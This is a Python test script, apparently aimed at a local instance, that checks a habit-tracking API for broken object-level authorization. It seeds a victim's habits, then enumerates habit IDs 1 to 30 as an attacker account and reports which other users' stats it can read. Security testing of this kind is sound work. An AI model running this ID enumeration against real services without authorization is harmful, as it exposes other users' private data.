from collections import Counter

import requests

from common import BASE_URL, auth_headers, check_local, get_token

ATTACKER = ("attacker@test.com", "AttackerPass123")
VICTIM = ("victim2@test.com", "CorrectHorse123")
MAX_ID = 30


def seed_victim_habits():
    headers = auth_headers(get_token(*VICTIM))
    for name in ["Morning run", "Journal", "Meditate"]:
        requests.post(f"{BASE_URL}/habits", json={"name": name}, headers=headers)


def main():
    check_local()
    seed_victim_habits()

    headers = auth_headers(get_token(*ATTACKER))
    r = requests.post(f"{BASE_URL}/habits", json={"name": "Attacker habit"}, headers=headers)
    own_id = r.json()["id"]

    statuses = Counter()
    exposed = []
    for habit_id in range(1, MAX_ID + 1):
        r = requests.get(f"{BASE_URL}/habits/{habit_id}/stats", headers=headers)
        statuses[r.status_code] += 1
        if r.status_code == 200 and habit_id != own_id:
            exposed.append(habit_id)

    print(f"Probed habit IDs 1-{MAX_ID} as {ATTACKER[0]} (owns habit {own_id})")
    print(f"Responses: {dict(statuses)}")
    print(f"Other users' habits exposed: {len(exposed)} {exposed}")


if __name__ == "__main__":
    main()